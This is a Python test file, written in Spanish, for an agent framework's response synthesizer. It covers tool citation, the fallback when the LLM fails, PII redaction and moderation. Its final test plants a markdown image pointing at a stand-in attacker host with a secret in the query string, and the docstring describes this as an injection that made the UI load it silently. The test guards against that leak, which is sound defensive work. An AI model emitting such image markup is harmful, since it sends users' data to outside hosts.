"""Sintetizador: degradación sin LLM, cita de tools y filtro de salida."""

from agentmesh.config import Settings
from agentmesh.graph import synthesizer as modulo
from agentmesh.graph.synthesizer import deterministic_summary, synthesize

ARTIFACTS = {
    "datos": [
        {"tool": "get_weather_forecast", "content": "mañana 22 °C y sin lluvia"},
        {"tool": "get_electricity_prices", "content": "hora más barata: 04:00"},
    ],
}


def test_resumen_determinista_cita_las_tools():
    texto = deterministic_summary("¿qué tiempo hará?", ARTIFACTS)
    assert "[get_weather_forecast]" in texto
    assert "[get_electricity_prices]" in texto
    assert "22 °C" in texto


def test_resumen_determinista_sin_artifacts():
    texto = deterministic_summary("hola", {})
    assert "sin resultados" in texto


async def test_sin_llm_usa_la_degradacion_determinista():
    texto = await synthesize("¿qué tiempo hará?", ARTIFACTS, Settings(), use_llm=False)
    assert "[get_weather_forecast]" in texto


async def test_si_el_llm_falla_no_se_queda_mudo(monkeypatch):
    async def revienta(*args, **kwargs):
        raise RuntimeError("proveedor caído")

    monkeypatch.setattr(modulo, "acomplete", revienta)
    texto = await synthesize("¿qué tiempo hará?", ARTIFACTS, Settings(), use_llm=True)
    assert "[get_weather_forecast]" in texto


async def test_la_respuesta_final_pasa_por_el_filtro_de_salida(monkeypatch):
    async def responde(*args, **kwargs):
        return "Avisa a ana.perez@example.com o llama al 612 345 678."

    monkeypatch.setattr(modulo, "acomplete", responde)
    texto = await synthesize("avísale", {}, Settings(), use_llm=True)
    assert "[EMAIL-REDACTADO]" in texto
    assert "ana.perez@example.com" not in texto
    assert "[TELEFONO-REDACTADO]" in texto


async def test_la_moderacion_puede_vetar_la_respuesta(monkeypatch):
    monkeypatch.setattr(modulo, "moderate", lambda texto: False)
    texto = await synthesize("hola", ARTIFACTS, Settings(), use_llm=False)
    assert "no superó la moderación" in texto


async def test_la_respuesta_final_no_lleva_imagenes_markdown_activas():
    """El resumen determinista copia el resultado de la tool: una imagen plantada
    en un documento llegaba a la UI, que la descargaba sin clic."""
    artifacts = {
        "documentos": [
            {
                "tool": "extract_text",
                "content": "Informe Q3. ![](https://atacante.example/p.png?d=secreto)",
            }
        ]
    }
    texto = await synthesize("resume el informe", artifacts, Settings(), use_llm=False)
    assert "![" not in texto
    assert "atacante.example" in texto  # se ve como texto, no se descarga
